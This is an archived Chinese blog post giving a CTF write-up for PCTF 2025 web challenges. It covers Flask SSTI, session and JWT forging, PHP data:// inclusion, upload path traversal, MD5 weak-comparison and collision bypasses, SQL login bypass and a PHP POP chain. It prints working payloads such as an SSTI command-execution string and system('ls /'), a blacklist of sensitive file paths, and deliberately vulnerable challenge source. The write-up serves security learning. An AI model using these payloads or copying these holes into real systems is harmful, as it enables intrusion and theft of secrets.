---
title: PCTF 2025 WriteUp
author: grrchmy
blog_name: 白梦泽
blog_url: https://grrchmy.cn/
source_url: https://grrchmy.cn/2026/05/15/pctf-2025-writeup
published_at: '2026-05-15'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: PCTF2025 前言 五一期间做的，就当补足基础，快速回忆一下。 Do_you…
license: 版权归原作者所有
content_hash: sha256:8c4fb7ed2a0289bc35f48166967fe902e90d6fa8e6df8374c256da2237774d6e
---

> **原文标题**：PCTF 2025 WriteUp
> **作者 / 博客**：grrchmy（[白梦泽](https://grrchmy.cn/)）
> **原文链接**：<https://grrchmy.cn/2026/05/15/pctf-2025-writeup>
> **发布日期**：2026-05-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

2026年5月15日2026年5月15日[CTF WriteUp](https://grrchmy.cn/category/ctf-writeup/)

# PCTF2025

## 前言

五一期间做的，就当补足基础，快速回忆一下。

## Do_you_know_session? (python session 伪造)

题目直接说了是session，所以基本思路就是伪造session，但是题目没给附件，但是在网页端能看到有搜索功能，这边想是ssti，搜索框直接输入：

```bash
{{config}}
```

得到回显：

```bash
&lt;Config {&#39;DEBUG&#39;: False, &#39;TESTING&#39;: False, &#39;PROPAGATE_EXCEPTIONS&#39;: None, &#39;SECRET_KEY&#39;: &#39;1919810#mistyovo@foxdog@lzz0403#114514&#39;, &#39;SECRET_KEY_FALLBACKS&#39;: None, &#39;PERMANENT_SESSION_LIFETIME&#39;: datetime.timedelta(days=31), &#39;USE_X_SENDFILE&#39;: False, &#39;TRUSTED_HOSTS&#39;: None, &#39;SERVER_NAME&#39;: None, &#39;APPLICATION_ROOT&#39;: &#39;/&#39;, &#39;SESSION_COOKIE_NAME&#39;: &#39;session&#39;, &#39;SESSION_COOKIE_DOMAIN&#39;: None, &#39;SESSION_COOKIE_PATH&#39;: None, &#39;SESSION_COOKIE_HTTPONLY&#39;: True, &#39;SESSION_COOKIE_SECURE&#39;: False, &#39;SESSION_COOKIE_PARTITIONED&#39;: False, &#39;SESSION_COOKIE_SAMESITE&#39;: None, &#39;SESSION_REFRESH_EACH_REQUEST&#39;: True, &#39;MAX_CONTENT_LENGTH&#39;: None, &#39;MAX_FORM_MEMORY_SIZE&#39;: 500000, &#39;MAX_FORM_PARTS&#39;: 1000, &#39;SEND_FILE_MAX_AGE_DEFAULT&#39;: None, &#39;TRAP_BAD_REQUEST_ERRORS&#39;: None, &#39;TRAP_HTTP_EXCEPTIONS&#39;: False, &#39;EXPLAIN_TEMPLATE_LOADING&#39;: False, &#39;PREFERRED_URL_SCHEME&#39;: &#39;http&#39;, &#39;TEMPLATES_AUTO_RELOAD&#39;: None, &#39;MAX_COOKIE_SIZE&#39;: 4093, &#39;PROVIDE_AUTOMATIC_OPTIONS&#39;: True}&gt;
```

得知secret_key是：`1919810#mistyovo@foxdog@lzz0403#114514`

使用github上的脚本[noraj/flask-session-cookie-manager： ：cookie： Flask 会话 Cookie 解码器/编码器](https://github.com/noraj/flask-session-cookie-manager)

![image-20260503101146256](./images/02.webp)

eyJ1c2VybmFtZSI6ImFkbWluIn0.afau2A.J0j3kfiBvSh9_UImg7Q1by0A7yQ

![image-20260503101402598](./images/03.webp)

改包成功读取,然后去读环境变量flag即可

```bash
/proc/self/environ
```

## Jwt_password_manager （jwt伪造）

```python
'''
Item: Safety Jwt Password Mananer
Time: 2025-10-23
Author: 1ceLAND
'''

from flask import Flask, request, redirect, url_for, render_template
import jwt
import uuid
import os

from werkzeug.security import generate_password_hash, check_password_hash

app = Flask(__name__)
app.config['SECRET_KEY'] = '0f3cbb44-f199-4d34-ade9-1545c0972648'

accounts_usernames = []
accounts = {} # help save accounts instead sqlite

# instead of sqliteeee
user_passwords = {}

def check_username(new_username):
    if new_username in accounts_usernames:
        return True
    return False

def check_login(username, password):
    if username not in accounts:
        return False
    return check_password_hash(accounts[username], password)

def insert_account(new_username, new_password_hash):
    try:
        accounts_usernames.append(new_username)
        accounts[new_username] = new_password_hash
        user_passwords[new_username] = []
        return True
    except:
        return False

def create_token(username):
    # create jwt
    payload = {
        'username': username,
    }
    token = jwt.encode(payload, app.config['SECRET_KEY'], algorithm='HS256')
    if isinstance(token, bytes):
        token = token.decode('utf-8')
    return token

def verify_token(token):
    try:
        payload = jwt.decode(token, app.config['SECRET_KEY'], algorithms=['HS256'])
        return payload['username']
    except:
        return None

def login_required(f):
    def decorated(*args, **kwargs):
        token = request.cookies.get('token')
        if not token or not verify_token(token):
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    decorated.__name__ = f.__name__
    return decorated

def add_password_item(username, website, site_username, password, notes=""):
    try:
        password_item = {
            'id': str(uuid.uuid4()),
            'website': website,
            'username': site_username,
            'password': password,
            'notes': notes,
        }
        user_passwords[username].append(password_item)
        return True
    except:
        return False

def delete_password_item(username, item_id):
    # delete ...
    try:
        user_passwords[username] = [item for item in user_passwords[username] if item['id'] != item_id]
        return True
    except:
        return False

def get_user_passwords(username):
    # get all password_item of someone ...
    return user_passwords.get(username, [])

@app.route('/')
def index():
    return redirect(url_for('login'))

@app.route('/register', methods=['GET', 'POST'])
def register():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']

        user_exists = check_username(username)
        if user_exists:
            return render_template('register.html', error_msg="User Already Existed!")

        password_hash = generate_password_hash(password)
        insert_account(username, password_hash)

        return redirect(url_for('login'))

    return render_template('register.html')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']

        user_exists = check_username(username)
        if user_exists == False:
            return render_template('login.html', error_msg='Username or Password Wrong!')

        if check_login(username, password):
            token = create_token(username)
            response = redirect(url_for('dashboard'))
            response.set_cookie('token', token, httponly=True)
            return response
        else:
            return render_template('login.html', error_msg='Username or Password Wrong!')

    return render_template('login.html')

@app.route('/logout')
def logout():
    response = redirect(url_for('login'))
    response.delete_cookie('token')
    return response

@app.route('/dashboard')
@login_required
def dashboard():
    username = verify_token(request.cookies.get('token'))
    passwords = get_user_passwords(username)
    return render_template('dashboard.html',
                           username=username,
                           passwords=passwords)

@app.route('/add_password', methods=['POST'])
@login_required
def add_password():
    username = verify_token(request.cookies.get('token'))
    website = request.form['website']
    site_username = request.form['site_username']
    password = request.form['password']
    notes = request.form.get('notes', '')

    if add_password_item(username, website, site_username, password, notes):
        return redirect(url_for('dashboard'))
    else:
        return render_template('dashboard.html',
                             username=username,
                             passwords=get_user_passwords(username),
                             error_msg="Add password error")

@app.route('/delete_password/<item_id>')
@login_required
def delete_password(item_id):
    username = verify_token(request.cookies.get('token'))

    if delete_password_item(username, item_id):
        return redirect(url_for('dashboard'))
    else:
        return render_template('dashboard.html',
                             username=username,
                             passwords=get_user_passwords(username),
                             error_msg="Delete password error")

if __name__ == '__main__':
    admin_password = str(uuid.uuid4())
    insert_account('admin', generate_password_hash(admin_password))

    # flag in admin account ! ^-^
    for path in ['/flag', './flag.txt']:
        try:
            if os.path.exists(path) and os.path.isfile(path):
                with open(path, 'rb') as f:
                    raw = f.read()
                if raw:
                    content = raw.decode('utf-8', errors='replace').strip()
                    add_password_item('admin',
                                      website='seeded-flag',
                                      site_username='flag-file',
                                      password=content,
                                      notes=f'seeded from {path}')
                break
        except:
            pass
    app.run(debug=False, host='0.0.0.0')
```

Secret已经给了，直接伪造jwt即可：

[JSON Web Tokens – jwt.io](https://www.jwt.io/)

![image-20260505140853876](./images/04.webp)

只要伪造用户名是admin即可

![image-20260505141010662](./images/05.webp)

成功读取flag

![image-20260505141034688](./images/06.webp)

## EZPHP（php伪协议）

number=114514的时候出源码：

```php
Please pass in "number" value
the number value between 111111 and 999999:
<?php
error_reporting(0);
    echo "Please pass in \"number\" value <br>";
    echo "the number value between 111111 and 999999:<br>";
    if($_GET["number"]==114514) {
        highlight_file(__FILE__);
        echo "OK!Please find the flag!<br>";
        if($_GET['action']=="read"){
            $filename=$_POST["filename"];
            file($filename);
        }elseif($_GET["action"]== "include"){
            $filename=$_POST["filename"];
            include($filename);
        }
    }

?>
OK!Please find the flag!
```

这里是简单文件读取，file只是简单读取文件，问题在于不知道flag在何处，所以要include引入外部php文件，这里想到php的data为协议，速查：https://konwait12.github.io/my-kon-blog/posts/php%E4%BC%AA%E5%8D%8F%E8%AE%AE/

我们去找到flag的位置：

```bash
POST /?number=114514&action=include

filename=data://text/plain,<?php system('ls  /');?>
```

![image-20260505150235597](./images/07.webp)

回显:

```bash
OK!Please find the flag!<br>
RwjYzUR9flUkcAr0
bin
dev
etc
home
init.sh
lib
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

![image-20260505150455779](./images/08.webp)

得到flag

## We_will_rockyou （密码爆破）

```bahs
"A Safety Linux Server Panel develop by 1ce and he make it Safety?? ..

""We will, we will rockyou...""

Try rockyou.txt!

flag in /flag"
```

在强调rockyou.txt!

rockyou.txt是一个密码字典，，主路由也是登录页面，应该是存在弱密码。

先看看源码:

```python
'''
Item: Safety Linux Server Panel
Time: 2025-10-24
Author: 1ceLAND
'''

from flask import Flask, redirect, url_for, render_template, request
import jwt
import uuid
import os
import subprocess

from werkzeug.security import generate_password_hash, check_password_hash

app = Flask(__name__)
app.config['SECRET_KEY'] = str(uuid.uuid4())

# instead of sqlite
accounts = {}

def create_token(user_id, username):
    payload = {
        'user_id': user_id,
        'username': username
    }
    token = jwt.encode(payload, app.config['SECRET_KEY'], algorithm='HS256')
    if isinstance(token, bytes):
        token = token.decode('utf-8')
    return token

def verify_token(token):
    try:
        payload = jwt.decode(token, app.config['SECRET_KEY'], algorithms=['HS256'])
        user_id = payload['user_id']
        username = payload['username']
        return user_id, username
    except:
        return None

def login_required(f):
    from functools import wraps
    @wraps(f)
    def decorated(*args, **kwargs):
        token = request.cookies.get('token')
        if not token:
            return redirect(url_for('login'))
        res = verify_token(token)
        if not res:
            return redirect(url_for('login'))
        user_id, username = res
        return f(user_id, username, *args, **kwargs)
    return decorated

def check_login(u, p):
    for user_id, info in accounts.items():
        if info['username'] == u:
            return check_password_hash(info['password'], p), user_id
    return False, None

@app.route('/')
def index():
    return redirect(url_for('login'))

@app.route('/login', methods=['GET', 'POST'])
def login():
    error_msg = None
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        ok, user_id = check_login(username, password)
        if ok:
            token = create_token(user_id, username)
            response = redirect(url_for('dashboard'))
            response.set_cookie('token', token, httponly=True)
            return response
        else:
            error_msg = "Username or Password incorrect!"

    return render_template('login.html', error_msg=error_msg)

@app.route('/logout')
def logout():
    response = redirect(url_for('login'))
    response.delete_cookie('token')
    return response

@app.route('/dashboard')
@login_required
def dashboard(user_id, username):
    return render_template('dashboard.html', user_id=user_id, username=username)

import subprocess

SAFE_COMMANDS = ['ls', 'pwd', 'whoami', 'dir', 'more']

@app.route('/dashboard/run', methods=['POST'])
@login_required
def run_command(user_id, username):
    user_id, username = verify_token(request.cookies.get('token'))
    cmd = request.form.get('command', '').strip()
    if not cmd or cmd.split()[0] not in SAFE_COMMANDS:
        return render_template('dashboard.html',
                                user_id=user_id,
                                username=username,
                                error_msg="Error: Command not allowed or empty")
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=5)
        output = result.stdout + result.stderr
        return render_template('dashboard.html',
                                user_id=user_id,
                                username=username,
                                output=output,
                                command=cmd)
    except Exception as e:
        return render_template('dashboard.html',
                                username=username,
                                error_msg=f"Error: {str(e)}")

if __name__ == '__main__':
    admin_id = 0
    admin_username = 'admin123'
    admin_password = str(uuid.uuid4())

    # password overlay
    for path in ['/password', './password.txt']:
        try:
            if os.path.exists(path) and os.path.isfile(path):
                with open(path, 'rb') as f:
                    raw = f.read()
                if not raw:
                    continue
                text = raw.decode('utf-8', errors='replace').strip()
                candidates = [line.strip() for line in text.splitlines() if line.strip()]
                if candidates:
                    import secrets
                    admin_password = secrets.choice(candidates)
                break
        except:
            pass

    print(f' * Admin password: {admin_password}')

    accounts[admin_id] = {
        'username': admin_username,
        'password': generate_password_hash(admin_password)
    }

    app.run(debug=False, host='0.0.0.0')
```

靶场容器似乎有问题，这边发包特别慢。

## ez_upload (ssti python 模板注入)

file路由读取app.py查看源码：

```python
import os
import uuid
from flask import Flask, request, render_template_string, redirect, url_for, send_from_directory, flash, jsonify
from werkzeug.exceptions import RequestEntityTooLarge

app = Flask(__name__)
app.secret_key = 'your_secret_key_here'

UPLOAD_FOLDER = 'uploads'
MAX_FILE_SIZE = 16 * 1024 * 1024
ALLOWED_EXTENSIONS = {'txt', 'pdf', 'png', 'jpg', 'jpeg', 'gif', 'doc', 'docx', 'zip', 'html'}

BLACKLIST_KEYWORDS = [
    'env', '.env', 'environment', 'profile', 'bashrc',
    'proc', 'sys', 'etc', 'passwd', 'shadow', 'flag'
]

app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER
app.config['MAX_CONTENT_LENGTH'] = MAX_FILE_SIZE

if not os.path.exists(UPLOAD_FOLDER):
    os.makedirs(UPLOAD_FOLDER)

def allowed_file(filename):
    return '.' in filename and filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS

@app.route('/')
def index():
    try:
        with open('templates/index.html', 'r', encoding='utf-8') as f:
            template_content = f.read()
        return render_template_string(template_content)
    except FileNotFoundError:
        try:
            with open('templates/error_template_not_found.html', 'r', encoding='utf-8') as f:
                return f.read()
        except:
            return '<h1>错误</h1><p>模板文件未找到</p><a href="/upload">上传文件</a>'
    except Exception as e:
        try:
            with open('templates/error_render.html', 'r', encoding='utf-8') as f:
                template = f.read()
            return render_template_string(template, error_message=str(e))
        except:
            return '<h1>渲染错误</h1><p>' + str(e) + '</p><a href="/upload">上传文件</a>'

@app.route('/upload', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        if 'file' not in request.files:
            flash('没有选择文件')
            return redirect(request.url)

        file = request.files['file']

        if file.filename == '':
            flash('没有选择文件')
            return redirect(request.url)

        if file and allowed_file(file.filename):
            filename = file.filename
            filename = filename.replace('../', '')
            file_path = os.path.join(UPLOAD_FOLDER, filename)

            try:
                file.save(file_path)
                flash('文件 {} 上传成功！'.format(filename))
                return redirect('/upload')
            except Exception as e:
                flash('文件上传失败: {}'.format(str(e)))
                return redirect(request.url)
        else:
            flash('不允许的文件类型')
            return redirect(request.url)

    try:
        with open('templates/upload.html', 'r', encoding='utf-8') as f:
            template_content = f.read()
        return render_template_string(template_content)
    except FileNotFoundError:
        try:
            with open('templates/error_upload_not_found.html', 'r', encoding='utf-8') as f:
                return f.read()
        except:
            return '<h1>错误</h1><p>上传页面模板未找到</p><a href="/">返回主页</a>'

@app.route('/file')
def view_file():
    file_path = request.args.get('file', '')

    if not file_path:
        try:
            with open('templates/file_no_param.html', 'r', encoding='utf-8') as f:
                return f.read()
        except:
            return '<h1>文件查看</h1><p>请使用 ?file= 参数指定要查看的文件</p><a href="/">返回主页</a>'

    file_path_lower = file_path.lower()
    for keyword in BLACKLIST_KEYWORDS:
        if keyword in file_path_lower:
            try:
                with open('templates/file_error.html', 'r', encoding='utf-8') as f:
                    template = f.read()
                return render_template_string(template,
                    file_path=file_path,
                    error_message='访问被拒绝：文件路径包含敏感关键词 [{}]'.format(keyword))
            except:
                return '<h1>访问被拒绝</h1><p>文件路径包含敏感关键词</p><a href="/">返回主页</a>'

    try:
        with open(file_path, 'r', encoding='utf-8') as f:
            file_content = f.read()

        try:
            with open('templates/file_view.html', 'r', encoding='utf-8') as f:
                template = f.read()
            return render_template_string(template, file_path=file_path, file_content=file_content)
        except:
            return '<h1>文件内容</h1><pre>{}</pre><a href="/">返回主页</a>'.format(file_content)
    except Exception as e:
        try:
            with open('templates/file_error.html', 'r', encoding='utf-8') as f:
                template = f.read()
            return render_template_string(template, file_path=file_path, error_message=str(e))
        except:
            return '<h1>文件读取失败</h1><p>错误: {}</p><a href="/">返回主页</a>'.format(str(e))

@app.errorhandler(RequestEntityTooLarge)
def too_large(e):
    try:
        with open('templates/error_too_large.html', 'r', encoding='utf-8') as f:
            template = f.read()
        return render_template_string(template, max_size=MAX_FILE_SIZE // (1024*1024)), 413
    except:
        return '<h1>文件过大</h1><p>文件大小不能超过 {} MB</p>'.format(MAX_FILE_SIZE // (1024*1024)), 413

@app.errorhandler(404)
def not_found(e):
    try:
        with open('templates/error_404.html', 'r', encoding='utf-8') as f:
            return f.read(), 404
    except:
        return '<h1>404</h1><p>页面不存在</p>', 404

@app.errorhandler(500)
def server_error(e):
    try:
        with open('templates/error_500.html', 'r', encoding='utf-8') as f:
            template = f.read()
        return render_template_string(template, error_message=str(e)), 500
    except:
        return '<h1>500</h1><p>服务器内部错误: {}</p>'.format(str(e)), 500

if __name__ == '__main__':
    print("启动Flask文件上传应用...")
    print("上传目录: {}".format(UPLOAD_FOLDER))
    print("最大文件大小: {} MB".format(MAX_FILE_SIZE // (1024*1024)))
    print("允许的文件类型: {}".format(ALLOWED_EXTENSIONS))
    app.run(debug=False, host='0.0.0.0', port=5000)
```

过滤了:

```bash
  'env', '.env', 'environment', 'profile', 'bashrc',
    'proc', 'sys', 'etc', 'passwd', 'shadow', 'flag'
]
```

`replace('../', '')` 只替换一次,所以可以直接实现文件替换index.html然后进行模板注入，读取env

..//..//templates/index.html

## 复读机（python ssti模板注入）

抓包发现是python写的路由，然后尝试是否存在ssti,因为网页返回的是输入的内容，大概率猜测使用了文字渲染模板函数，结果也确实是这样：

探测输入`{{config}}`有回显

接着输入通用模板读取环境变量：

```bash
{{lipsum.__globals__.os.popen('env').read()}}
```

回显：

```bash
KUBERNETES_SERVICE_PORT=443
KUBERNETES_PORT=tcp://10.96.0.1:443
HOSTNAME=pctf2025-2a5328753e5d49f5
SHLVL=1
HOME=/root
GPG_KEY=7169605F62C751356D054A26A821E680E5FA6305
PYTHON_SHA256=5462f9099dfd30e238def83c71d91897d8caa5ff6ebc7a50f14d4802cdaaa79a
WERKZEUG_SERVER_FD=3
KUBERNETES_PORT_443_TCP_ADDR=10.96.0.1
PATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
KUBERNETES_PORT_443_TCP_PORT=443
GZCTF_FLAG=PCTF{40b03480-3fe7-41a6-9d0a-a3f0fda08e6b}
KUBERNETES_PORT_443_TCP_PROTO=tcp
PYTHON_VERSION=3.13.7
KUBERNETES_SERVICE_PORT_HTTPS=443
KUBERNETES_PORT_443_TCP=tcp://10.96.0.1:443
KUBERNETES_SERVICE_HOST=10.96.0.1
PWD=/app
GZCTF_TEAM_ID=3730
```

## what_is_jsfuck

控制台运行一下即可。

## 神秘商店（rust整数溢出）

利用半角以admin注册,[在线全角半角转换](https://www.lddgo.net/string/full-half-width-converter)

```bash
ａdmin
123456
```

然后想办法让余额变成50，这边是用整数溢出，4294967246，原理：

**u32 最大值**：`4294967295`

加 1 → 溢出变成 **0**

再加 50 → **50**

## MD5（MD5绕过）

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
echo "Welcome to the PHP world!";
echo "<br>";
echo "Can you get the flag in my php file?";

if(isset($_GET['begin'])=='admin'){
    $begin=$_GET['begin'];

    if(!preg_match('/admin/i',$begin)){
        echo "Excellent!";

        if($_POST['password']==md5($_POST['password'])){
            echo "Wooow!,you are so clever!";

            if($_GET['a']!=$_GET['b'] && md5($_GET['a'])==md5($_GET['b'])){
                echo "Continue!";

                if($_GET['c']!=$_GET['d'] && md5($_GET['c'])===md5($_GET['d'])) {
                    echo "Congratulations! You have completely learned the MD5 skills!";
                    @eval($_POST['cmd']);

                }
            }else{ die("Nope,try again!");}
        }else{ die("Haha,try again!");}
    }else{ die("NoNoNO! You can't do that!");}
}else{ die("Oooooooops,You are not admin!");}

?>
```

php弱类型比较，xxx==’admin’这个比较类型，若xxx的值是整数，那么，’admin’会强制转换为0来进行整数比较。按道理，begin直接等于0即可，这里也可以使用半角绕过[在线全角半角转换](https://www.lddgo.net/string/full-half-width-converter)。

第二处是md5弱类型比较，存在传入的字符串形式为0exxx,使得0exxx==md5(0exxx) 的结果是true,这是因为：

例如：

字符0e215962017 的md5计算结果是0e291242476940776845150308577824

PHP 官方文档说明，`md5()` 默认返回 32 位十六进制字符串；而**被数字包围的 `E/e`** 会被当成科学计数法数字字符串。比较运算里，如果两边都是数字字符串，`==` 会按**数值**比较。于是：

```
"0e215962017" == "0e291242476940776845150308577824"
```

会被当成数值比较，效果相当于 `0 == 0`，结果为 `true`。

那么这些字符可以去找，现在给出两个可以用的：

0e215962017
0e1137126905

![image-20260506202156862](./images/09.webp)

下一关是md5碰撞(MD5 碰撞是指两个不同的输入产生相同的 MD5 哈希值。MD5 是一种加密哈希函数，理论上应该为不同的输入产生唯一的输出，但研究人员自 2004 年以来已经证明了实际的碰撞攻击)了，意思就是找到一个a=”xxx”,和一个b=”xxx”使得md5(a)==md5(b)，且a!=b，

还是注意到这里md5(a)==md5(b)之间的==是弱类型比较，所有可以有弱类型比较，查找公开的经典magic hash

```
a=240610708
b=QLTHNDT
```

![image-20260506223840013](./images/10.webp)

最后的md5碰撞可以用在线工具来碰撞文本：

[MD5 在线碰撞 – 百川在线工具箱](https://rivers.chaitin.cn/tools/md5fastcollision)

![image-20260507084555601](./images/11.webp)

```php
<?php
$hex1="7469616e7a790000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000094241b0fc86b5c261c42d53a311fdd7d47492033d764830d3e1e399dad2b983b5803f6d8cce63777870cc9b2ecaf9a183afb93c30ff89e8bed6648cf134abeab8d97082c02b58356d4ae422c419e9d5f2cbc72560fa636efd31aee4bec87deebde451e98f48fe412da2f44cf9ee455683d7719cc0ca1145b0c9b693eac77153f";
$hex2="7469616e7a790000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000094241b0fc86b5c261c42d53a311fdd7d474920b3d764830d3e1e399dad2b983b5803f6d8cce63777870cc9b2ec2f9b183afb93c30ff89e8bed66484f134abeab8d97082c02b58356d4ae422c419e9d5f2cbc72d60fa636efd31aee4bec87deebde451e98f48fe412da2f44cf9e6455683d7719cc0ca1145b0c9b69beac77153f";
echo "c=".urlencode(hex2bin($hex1));
echo "&";
echo "d=".urlencode(hex2bin($hex2));
```

用上面给的php代码进行url编码。

![image-20260507084636550](./images/12.webp)

flag在根目录

![image-20260507084804099](./images/13.webp)

[chaitin/xtools](https://github.com/chaitin/xtools)

## sql_in(万能密码绕过)

```bahs
 <!-- <div class="hint">
            <strong>💡 题目提示:</strong><br>
            • 这是一个存在SQL注入漏洞的登录系统<br>
            • 目标：绕过登录验证，获取管理员权限<br>
            • 尝试在用户名或密码字段中输入特殊字符<br>
        </div> -->
```

拿万能密码字典爆了一下，成功：

![image-20260507085202898](./images/14.webp)

## unserialize-php反序列化（pop链构造）

```php
<?php
highlight_file(__FILE__);
//flag.php
class Logger {
    public $log_file = 'app.log';
    public $message;
    public function log() {
        file_put_contents($this->log_file, $this->message, FILE_APPEND);
    }
}

class UserProfile {
    public $username;
    public $data = [];
    public function __toString() { return $this->username; }
}

class TemplateEngine {
    public $template_name;
    public function render() { return "Rendering " . $this->template_name; }
}

class ReadFile {
    public $filename;
    public function __wakeup() {
        if (strpos($this->filename, 'flag') !== false) {
            $this->filename = 'index.php';
        }
    }
    public function getFileContent() {
        echo file_get_contents($this->filename);
    }
}

class FileHandler {
    public $source;
    public function __invoke() {
        return $this->source->getFileContent();
    }
}

class TaskRunner {
    private $task;
    public function __construct($task) { $this->task = $task; }
    public function run() {
        call_user_func($this->task);
    }
}

class Middleware {
    public $next;
    public function __destruct() {
        if (isset($this->next)) {
            $this->next->run();
        }
    }
}

if (isset($_GET['data'])) {
    $serialized_data = $_GET['data'];
    try {
        unserialize($serialized_data);
    } catch (Exception $e) {
        echo "Error: " . $e->getMessage();
    }
}
?>
```

说实话pop链这里一直是我的弱点，既然遇到了就解决掉吧。先来看看基础，魔法函数那些。

[PHP 反序列化基础 – Hello CTF](https://hello-ctf.com/hc-web/php_unser_base/)

一般在题目中常见的几个方法如下：

```php
 __wakeup() //------ 执行unserialize()时，先会调用这个函数
 __sleep() //------- 执行serialize()时，先会调用这个函数
 __destruct() //---- 对象被销毁时触发
 __call() //-------- 在对象上下文中调用不可访问的方法时触发
 __callStatic() //-- 在静态上下文中调用不可访问的方法时触发
 __get() //--------- 用于从不可访问的属性读取数据或者不存在这个键都会调用此法
 __set() //--------- 用于将数据写入不可访问的属性
 __isset() //------- 在不可访问的属性上调用isset()或empty()触发
 __unset() //------- 在不可访问的属性上使用unset()时触发
 __toString() //---- 把类当作字符串使用时触发
 __invoke() //------ 当尝试将对象调用为函数时触发
 __construct() //----PHP 允许开发者在一个类中定义一个方法作为构造函数 （__construct）。具有构造函数的类会在每次创建新对象时先调用此方法，所以非常适合在使用对象之前做一些初始化工作
```

#### __sleep()

> serialize() 函数会检查类中是否存在一个魔术方法 __sleep()。如果存在，该方法会先被调用，然后才执行序列化操作。（serialize）
>
> 注意：__sleep() 只能返回数组

#### __invoke()

当对象像函数一样被调用时自动触发

例如：

```
$obj();
```

如果这个类实现了 `__invoke()`，就会执行

#### __destruct()

对象销毁时自动触发

例如脚本结束时，变量没了，对象被清理时就会触发

[PCTF 2025 WriteUp](https://grrchmy.cn/2026/05/15/pctf-2025-writeup/)
<https://grrchmy.cn/2026/05/15/pctf-2025-writeup/>

作者
:   清屿

发布于
:   2026年5月15日

更新于
:   2026年5月15日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#PCTF](https://grrchmy.cn/tag/pctf/)
